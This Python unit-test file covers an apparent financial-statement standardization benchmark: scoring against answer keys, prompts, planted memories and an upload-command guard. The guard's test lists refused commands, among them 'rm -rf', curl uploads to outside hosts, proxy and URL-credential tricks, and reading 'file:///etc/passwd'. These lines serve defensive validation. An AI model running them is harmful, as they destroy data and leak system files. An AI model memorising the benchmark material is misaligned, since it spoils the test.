"""The standardization ladder's scorer, fixtures and guards (no stack, no model)."""

import json
from pathlib import Path
from typing import Any

import pytest

from benchmarks.investor.fixture import (
  load_key,
  load_planted,
  read_memories,
  skill_text,
)
from benchmarks.investor.score import (
  Period,
  Received,
  Score,
  Standardized,
  planted_verdict,
  score,
)
from benchmarks.investor.tasks import (
  RUNGS,
  UploadRefused,
  prompt,
  reflect_prompt,
  run_upload,
  upload_argv,
)

pytestmark = pytest.mark.unit

KEY: dict[str, Any] = {
  "company": "Example Foods, Inc.",
  "ticker": "EXF",
  "form": "10-K",
  "fiscal_year": 2024,
  "period_end": "2024-12-31",
  "unit": "USD",
  "face_sections": ["Consolidated Statements of Income"],
  "tolerance": 500000,
  "face": [
    ["x:Revenue", "2024-01-01", "2024-12-31", 9000000000.0],
    ["x:Capex", "2024-01-01", "2024-12-31", 400000000.0],
  ],
  "lines": [
    ["tgt:Revenue", "2024-12-31", 9000000000.0],
    ["tgt:CapitalExpenditure", "2024-12-31", 400000000.0],
    ["tgt:Revenue", "2023-12-31", 8000000000.0],
  ],
}


def _fact(qname: str, value: float, end: str, source: str = "") -> dict[str, Any]:
  return {
    "elementQname": qname,
    "value": value,
    "periodEnd": end,
    "unit": "USD",
    "provenance": {"basis_note": source},
  }


class _Graph:
  """Answers the scorer's three reads from canned reports."""

  def __init__(self, received: list[dict], standardized: list[dict] | None) -> None:
    self._packages = {"rpt_received": ("income_statement", received)}
    if standardized is not None:
      self._packages["rpt_standardized"] = ("income_statement", standardized)

  def graphql(self, query: str) -> dict[str, Any]:
    if query.startswith("{ reports "):
      return {"reports": {"reports": [{"id": i} for i in self._packages]}}
    report = next(i for i in self._packages if i in query)
    if "standardization(" in query:
      record = {
        "mappingVersion": 1,
        "problems": [],
        "warnings": [],
        "checks": [{"ok": True}, {"ok": True}],
        "left": [],
      }
      return {"standardization": record if report == "rpt_standardized" else None}
    block_type, facts = self._packages[report]
    block = {"name": "Example: Statement", "blockType": block_type, "facts": facts}
    return {"reportPackage": {"items": [{"block": block}]}}


def _score(received: list[dict], standardized: list[dict] | None, finished=True):
  return score(_Graph(received, standardized), KEY, finished)  # pyright: ignore[reportArgumentType]


RECEIVED = [
  _fact("x:Revenue", 9000000000.0, "2024-12-31", "f.pdf#page=4"),
  _fact("x:Capex", 400000000.0, "2024-12-31", "f.pdf#page=6"),
]


def test_correct_when_every_line_of_the_fiscal_year_matches():
  result = _score(
    RECEIVED,
    [
      _fact("tgt:Revenue", 9000000000.0, "2024-12-31"),
      _fact("tgt:CapitalExpenditure", 400200000.0, "2024-12-31"),
    ],
  )
  assert result.outcome == "correct"
  assert result.received.held == 2
  assert result.received.names_page == 2
  assert result.standardized.checks_held == 2
  # The earlier year is scored beside the fiscal year and does not decide it.
  earlier = next(p for p in result.periods if p.period_end == "2023-12-31")
  assert earlier.missing == ["tgt:Revenue"]


def test_wrong_when_a_line_of_the_fiscal_year_differs():
  result = _score(
    RECEIVED,
    [
      _fact("tgt:Revenue", 9000000000.0, "2024-12-31"),
      _fact("tgt:CapitalExpenditure", 380000000.0, "2024-12-31"),
    ],
  )
  assert result.outcome == "wrong"
  year = next(p for p in result.periods if p.period_end == "2024-12-31")
  assert [d["line"] for d in year.differs] == ["tgt:CapitalExpenditure"]


def test_a_report_loaded_at_the_wrong_scale_holds_nothing_and_is_wrong():
  as_printed = [
    _fact("x:Revenue", 9000.0, "2024-12-31"),
    _fact("x:Capex", 400.0, "2024-12-31"),
  ]
  result = _score(as_printed, [_fact("tgt:Revenue", 9000.0, "2024-12-31")])
  assert result.outcome == "wrong"
  assert result.received.held == 0
  assert result.received.not_in_truth == 2


def test_a_value_of_the_other_sign_is_read_but_not_held():
  flipped = [RECEIVED[0], _fact("x:PaymentsForCapex", -400000000.0, "2024-12-31")]
  result = _score(flipped, None)
  assert result.received.held == 1
  assert result.received.sign_only == 1
  assert result.received.not_in_truth == 0


@pytest.mark.parametrize(
  ("finished", "outcome"), [(True, "abstained"), (False, "incomplete")]
)
def test_nothing_stored(finished: bool, outcome: str):
  assert _score(RECEIVED, None, finished).outcome == outcome


def test_a_company_with_no_reviewed_key_is_stored_and_keeps_its_values():
  graph = _Graph(RECEIVED, [_fact("tgt:Revenue", 9000000000.0, "2024-12-31")])
  result = score(graph, {**KEY, "lines": []}, True)  # pyright: ignore[reportArgumentType]
  assert result.outcome == "stored"
  assert result.stored == [["tgt:Revenue", "2024-12-31", 9000000000.0]]


def test_the_two_upload_commands_the_product_returns_are_rebuilt(tmp_path: Path):
  file = tmp_path / "report.holon.jsonld"
  file.write_text("{}")
  url = "http://localhost:8333/bucket/key?X-Amz-Signature=abc&X-Amz-Expires=3600"
  report = (
    f"curl -fsS -X PUT -H 'Content-Type: application/json' --upload-file {file} {url}"
  )
  assert upload_argv(report, file) == [
    "curl",
    "-fsS",
    "-X",
    "PUT",
    "-H",
    "Content-Type: application/json",
    "--upload-file",
    str(file),
    url,
  ]
  document = (
    f"curl -sSf -X PUT -H 'Content-Type: application/pdf' --data-binary @{file} '{url}'"
  )
  assert upload_argv(document, file)[-3:] == ["--data-binary", f"@{file}", url]


def test_upload_stand_in_refuses_anything_else(tmp_path: Path):
  file = tmp_path / "report.holon.jsonld"
  file.write_text("{}")
  other = tmp_path / "other.json"
  other.write_text("{}")
  local = "http://localhost:8333/b/k"
  put = f"curl -X PUT --upload-file {file}"
  refused = [
    f"rm -rf {tmp_path}",
    "curl 'unterminated",
    f"curl -X PUT {local}",
    f"curl -X PUT --upload-file {other} {local}",
    f"curl -X PUT --data-binary @{other} {local}",
    f"curl -X PUT --data-binary {file} {local}",
    f"{put} https://example.com/b/k",
    f"{put} http://example.com/b/k",
    f"{put} http://localhost@example.com/b/k",
    f"{put} http://example.com/ --next {local}",
    f"{put} http://example.com/ {local}",
    f"{put} -o {tmp_path}/out {local}",
    f"{put} --config {other} {local}",
    f"{put} --proxy http://example.com {local}",
    f"{put} -d @{other} {local}",
    f"{put} --upload-file {other} {local}",
    f"curl -X PUT --upload-file {other} --data-binary @{file} {local}",
    f"curl -X POST --upload-file {file} {local}",
    f"{put} -H 'Authorization: Bearer x' {local}",
    f"{put} file:///etc/passwd",
  ]
  for command in refused:
    with pytest.raises(UploadRefused):
      upload_argv(command, file)
    text, failed = run_upload(command, file)
    assert failed, command
    assert "exit" not in text, command


def test_briefs_name_the_source_and_the_skill_document():
  key = load_key("KHC")
  path = Path("/tmp/report.pdf")
  for rung in RUNGS:
    text = prompt(rung, key, "Stand-in framework 0.2", path, "The rules")
    assert key["company"] in text
    assert "Stand-in framework 0.2" in text
    assert "The rules" in text
    assert (str(path) in text) == (rung != "S1")
  assert "The rules" not in prompt("S2", key, "Stand-in framework 0.2", path)


def test_the_ranking_is_stated_wherever_the_model_is_told():
  key = load_key("KHC")
  brief = prompt(
    "S2", key, "Stand-in framework 0.2", Path("/tmp/r.jsonld"), "The rules"
  )
  assert "the document outranks a note of your own" in brief
  assert "checked against this one before it is used" in brief
  rules = skill_text()
  assert "## What outranks what" in rules
  assert "not needed" in rules and "is not a memory that is wrong" in rules
  reflect = reflect_prompt(
    key, "Stand-in framework 0.2", None, "map_1", "rep_1", "tag", "The rules", "doc_1"
  )
  for tool in ("recall", "update-memory", "forget", "remember", "update-document"):
    assert f"`{tool}`" in reflect
  assert "not needed is not wrong" in reflect


def test_planted_memories_name_lines_the_key_holds():
  key = load_key("KHC")
  keyed = {q for q, end, _v in key["lines"] if end == key["period_end"]}
  planted = load_planted("KHC")
  assert {m["against"] for m in planted} == {"report", "document"}
  for memory in planted:
    assert memory["memory_type"] in ("review", "note")
    assert memory["moves"] and set(memory["moves"]) <= keyed


def test_a_planted_memory_is_judged_by_its_own_lines():
  key = {"period_end": "2024-12-28"}
  planted = [
    {"text": "a", "against": "report", "moves": ["tgt:A"]},
    {"text": "b", "against": "document", "moves": ["tgt:B", "tgt:C"]},
  ]
  year = Period(
    "2024-12-28",
    lines=3,
    right=1,
    missing=["tgt:C"],
    differs=[{"line": "tgt:X", "stored": 1.0, "key": 2.0}],
  )
  stored = Score("wrong", Received(), Standardized(report_ids=["r1"]), [year])
  verdict = planted_verdict(stored, key, planted, [{"text": "a"}])
  assert [v["lines_right"] for v in verdict] == [True, False]
  assert [v["memory"] for v in verdict] == ["as planted", "corrected or removed"]
  nothing = Score("abstained", Received(), Standardized(), [year])
  assert [v["lines_right"] for v in planted_verdict(nothing, key, planted, [])] == [
    None,
    None,
  ]


def test_memories_are_read_back_as_the_graph_holds_them():
  class Answer:
    status_code = 200

    def json(self) -> dict[str, Any]:
      return {
        "memories": [
          {"id": "mem_2", "text": "later", "tags": None, "created_at": "2026-02-01"},
          {
            "id": "mem_1",
            "text": "earlier, corrected",
            "memory_type": "note",
            "tags": ["t"],
            "created_at": "2026-01-01",
          },
        ]
      }

  class Graph:
    graph_id = "kg1"

    def api(self, method: str, path: str, **kwargs: Any) -> Answer:
      assert (method, path) == ("GET", "/v1/graphs/kg1/memory")
      return Answer()

  assert read_memories(Graph()) == [  # type: ignore[arg-type]
    {"text": "earlier, corrected", "memory_type": "note", "tags": ["t"]},
    {"text": "later"},
  ]


def test_the_skill_document_carries_every_line_definition():
  here = Path(__file__).resolve().parents[2] / "benchmarks" / "investor"
  spec = json.loads((here / "framework.json").read_text())
  lines = [e for e in spec["elements"] if e["kind"] == "line"]
  text = skill_text()
  assert not text.startswith("---")
  for element in lines:
    assert element["definition"] in text
    assert f"`{spec['prefix']}:{element['id']}`" in text


def test_keys_are_whole_and_only_a_reviewed_one_carries_lines():
  here = Path(__file__).resolve().parents[2] / "benchmarks" / "investor" / "keys"
  for path in sorted(here.glob("*.json")):
    key = load_key(path.stem)
    assert key["ticker"] == path.stem
    assert key["face"], path.name
    assert bool(key["lines"]) == bool(key.get("mapping")), path.name
    if key["lines"]:
      assert any(end == key["period_end"] for _q, end, _v in key["lines"]), path.name


def test_a_filer_style_is_a_framework_with_one_element_a_value():
  from benchmarks.investor.fixture import style_block, style_qname
  from robosystems.operations.standardization.styles import load_style

  style = load_style("CorporateFiler")
  block = style_block("CorporateFiler")
  names = [e["qname"] for e in block["elements"]]
  assert len(names) == len(set(names))
  declared = set(names)
  for arc in block["associations"]:
    assert arc["from_ref"] in declared and arc["to_ref"] in declared
  # Depreciation is on the income statement and among the cash flow
  # adjustments, and a filer states a different amount on each.
  row = "rs-gaap:DepreciationDepletionAndAmortization"
  assert style_qname(style, "income", row) != style_qname(style, "cashflow", row)
  assert block["metadata"]["identities"][0]["terms"] == [
    ["fs:Assets", 1],
    ["fs:LiabilitiesAndStockholdersEquity", -1],
  ]


def test_a_style_key_takes_its_lines_from_the_graphs_rows(tmp_path):
  from benchmarks.investor.graph_key import style_key

  graph = tmp_path / "sec.lbdb"
  graph.write_text("")
  rows = [
    {
      "row": "rs-gaap:Goodwill",
      "value": 5.0,
      "period_end": "2024-12-31",
      "basis": "placed",
      "check": None,
      "statement": "balance",
      "style": "CorporateFiler",
    },
    {
      "row": "rs-gaap:Assets",
      "value": 9.0,
      "period_end": "2024-12-31",
      "basis": "stated",
      "check": "holds",
      "statement": "balance",
      "style": "CorporateFiler",
    },
    {
      "row": "rs-gaap:NoSuchRow",
      "value": 1.0,
      "period_end": "2024-12-31",
      "basis": "placed",
      "check": None,
      "statement": "balance",
      "style": "CorporateFiler",
    },
  ]
  made, dropped = style_key(load_key("HSY"), rows, graph)
  assert made["lines"] == [
    ["fs:Assets", "2024-12-31", 9.0],
    ["fs:Goodwill", "2024-12-31", 5.0],
  ]
  assert dropped == ["balance rs-gaap:NoSuchRow"]
  assert "mapping" not in made and made["style"] == "CorporateFiler"
  assert made["provenance"]["stated_totals"] == {"holds": 1}


def test_the_style_keys_name_rows_the_style_has():
  from benchmarks.investor.fixture import style_block

  declared = {e["qname"] for e in style_block("CorporateFiler")["elements"]}
  folder = Path(__file__).parents[2] / "benchmarks/investor/keys/style/CorporateFiler"
  keys = sorted(folder.glob("*.json"))
  assert keys
  for path in keys:
    key = load_key(path.stem, "CorporateFiler")
    assert {qname for qname, _, _ in key["lines"]} <= declared


def test_a_style_block_says_it_is_a_style_and_names_each_row():
  from benchmarks.investor.fixture import style_block
  from robosystems.operations.standardization.styles import load_style

  block = style_block("CorporateFiler")
  said = block["metadata"]["style"]
  style = load_style("CorporateFiler")
  assert said["name"] == "CorporateFiler" and said["version"] == style.target.version
  declared = {e["qname"] for e in block["elements"]}
  for statement, rows in style.rows.items():
    assert set(said["rows"][statement]) == set(rows)
    assert set(said["rows"][statement].values()) <= declared


def test_a_filer_with_no_stand_in_key_is_keyed_from_its_latest_annual_report():
  from benchmarks.investor.graph_key import filer

  class Rows:
    def __init__(self, rows):
      self.rows = list(rows)

    def has_next(self):
      return bool(self.rows)

    def get_next(self):
      return self.rows.pop(0)

  class Graph:
    def execute(self, query, parameters):
      said = '{"scope": "filing", "filing": "%s", "statement": "cashflow"}'
      return Rows(
        [
          ["Example Foods", "0000000001", "2024-01-01", "2024-12-31", said % "a-24"],
          ["Example Foods", "0000000001", "2025-01-01", "2025-12-31", said % "a-25"],
          # A quarterly report states its year to date, never a year.
          ["Example Foods", "0000000001", "2026-01-01", "2026-06-30", said % "q-26"],
          [
            "Example Foods",
            "0000000001",
            "2025-01-01",
            "2025-12-31",
            '{"scope": "entity"}',
          ],
        ]
      )

  key = filer(Graph(), "EXMP")
  assert key is not None
  assert (key["accession"], key["period_start"], key["period_end"]) == (
    "a-25",
    "2025-01-01",
    "2025-12-31",
  )
  assert key["company"] == "Example Foods" and key["face"] == []


def test_a_keyed_amount_on_another_line_of_its_total_is_told_from_one_not_there():
  from benchmarks.investor.score import beside

  key = {
    "period_end": "2030-12-31",
    "tolerance": 0.5,
    "lines": [
      ["fs:DebtWithLeases", "2030-12-31", 90.0],
      ["fs:Goodwill", "2030-12-31", 40.0],
      ["fs:Cash", "2030-12-31", 10.0],
      ["fs:Inventory", "2030-12-31", 7.0],
      ["fs:Dash", "2030-12-31", 0.0],
    ],
  }
  stored = [
    ["fs:Debt", "2030-12-31", 90.0],
    ["fs:Goodwill", "2030-12-31", 40.0],
    ["fs:Cash", "2030-12-31", 12.0],
    ["fs:OtherCurrent", "2030-12-31", 7.0],
  ]
  groups = {
    "fs:DebtWithLeases": "balance:noncurrent liabilities",
    "fs:Debt": "balance:noncurrent liabilities",
    "fs:Goodwill": "balance:noncurrent assets",
    "fs:Cash": "balance:current assets",
    "fs:Inventory": "balance:current assets",
    "fs:OtherCurrent": "balance:current assets",
  }
  assert beside(key, stored, groups) == {
    "another_line": ["fs:DebtWithLeases as fs:Debt", "fs:Inventory as fs:OtherCurrent"],
    "zero": ["fs:Dash"],
    "not_there": ["fs:Cash"],
  }


def test_every_line_of_a_style_has_a_group():
  from benchmarks.investor.fixture import style_block, style_groups

  groups = style_groups("CorporateFiler")
  lines = {
    e["qname"]
    for e in style_block("CorporateFiler")["elements"]
    if (e.get("metadata") or {}).get("kind") == "line"
  }
  assert lines <= set(groups)
